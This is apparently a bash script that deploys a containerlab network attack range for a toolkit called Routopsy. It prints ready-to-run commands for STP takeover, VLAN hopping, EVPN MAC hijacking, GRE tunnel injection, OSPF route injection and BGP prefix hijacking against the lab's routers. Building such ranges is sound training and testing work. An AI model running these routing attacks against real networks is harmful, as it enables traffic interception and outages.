#!/usr/bin/env bash
# Deploy the Routopsy range.
#
# Two attacker vantages, because Routopsy has two execution models:
#   * scapy / raw-socket attacks (STP, VLAN-hop, GRE inject, EVPN hijack, every
#     --*-scan) run from the in-topology `attacker` container.
#   * dockerised-engine attacks (DRP route injection, BGP service hijack, FHRP
#     VIP takeover) deploy virtual routers via Docker, so they run from THIS
#     Docker host -- over the two host bridges this script creates (clabrangecore
#     for the routing core, clabrangek8s for the k8s/CNI segment), exactly as the
#     per-protocol ospf/bgp/vrrp labs do.
#
# The DC fabric creates kernel VXLAN netdevs and the WAN edges create GRE
# tunnels, so the host kernel must provide the vxlan and gre modules.
set -euo pipefail
cd "$(dirname "$0")"

sudo modprobe vxlan
sudo modprobe ip_gre
sudo modprobe gre

# Host bridges for the engine-attack segments; put the host on each.
for br in clabrangecore clabrangek8s; do
  ip link show "$br" >/dev/null 2>&1 || sudo ip link add "$br" type bridge
  sudo ip link set "$br" up
done
sudo ip addr replace 10.10.10.254/24 dev clabrangecore
sudo ip addr replace 10.50.50.254/24 dev clabrangek8s

sudo containerlab deploy -t routopsy-range.clab.yml

cat <<'MSG'

Range up (~19 nodes). Give it ~60-90s to converge. Two vantages:

== From the attacker container (scapy / raw-socket) ==
  A() { sudo docker exec clab-routopsyrange-attacker routopsy "$@"; }

  # Campus / L2 (attacker eth1)
  A --stp-scan     --interface eth1 --scan-timeout 8
  A --stp-takeover --interface eth1 --scan-timeout 20
  A --vlan-hop     --interface eth1 --vlan-native 1 --vlan-target 20 \
                   --vlan-target-ip 10.0.20.10 --vlan-src-ip 10.0.20.66 --vlan-count 6
  A --protocol vrrp --interface eth1 --scan --count 5          # detect the FHRP gateway

  # DC fabric: VXLAN data plane + EVPN control plane (attacker eth3)
  A --vxlan-scan  --interface eth3
  A --evpn-scan   172.31.0.9 --evpn-asn 65000 --evpn-local-ip 172.31.0.10 --evpn-router-id 10.200.0.66
  MAC=$(sudo docker exec clab-routopsyrange-dc-host2 cat /sys/class/net/eth1/address)
  A --evpn-hijack 172.31.0.9 --evpn-asn 65000 --evpn-local-ip 172.31.0.10 \
      --evpn-router-id 10.200.0.66 --evpn-victim-mac "$MAC" --evpn-vtep 10.200.0.66 \
      --evpn-vni 10100 --evpn-mobility-seq 10 --evpn-hold-time 60   # +--evpn-sticky to escalate

  # WAN / SD-WAN: GRE decap injection, VU#199397 (attacker eth4)
  A --gre-scan   172.31.31.2 --interface eth4 --gre-overlay 10.30.20.0/24 --scan-timeout 3
  A --gre-inject 172.31.31.2 --interface eth4 --gre-inner-target 10.30.20.11 --gre-count 3 --gre-listen 3
  A --gre-connect 172.31.31.2 --interface eth4 --gre-route 10.30.20.1/32     # then peer BGP over it

== From THIS Docker host (FRR / keepalived engine) ==
  (run from routopsy-toolkit/, e.g. sudo -E uv run routopsy ... -- needs Docker)

  # Routing core over clabrangecore (10.10.10.254)
  sudo -E uv run routopsy --protocol ospf --interface clabrangecore --scan
  sudo -E uv run routopsy --protocol ospf --interface clabrangecore --inject 10.66.66.0/24 --target 10.10.10.1
  sudo -E uv run routopsy --protocol bgp  --interface clabrangecore --scan --scan-timeout 20

  # k8s / CNI over clabrangek8s (10.50.50.254) -- flags k8s-node AS 64512 (Calico)
  sudo -E uv run routopsy --protocol bgp  --interface clabrangek8s --scan --scan-timeout 20
  sudo -E uv run routopsy --protocol bgp  --interface clabrangek8s --hijack 10.96.10.0/24 --target 10.50.50.1

Inspect any router:  sudo docker exec clab-routopsyrange-<node> vtysh -c "<cmd>"
Topology graph:      sudo containerlab graph -t routopsy-range.clab.yml   (serves a web view)

Tear down with ./destroy.sh
MSG
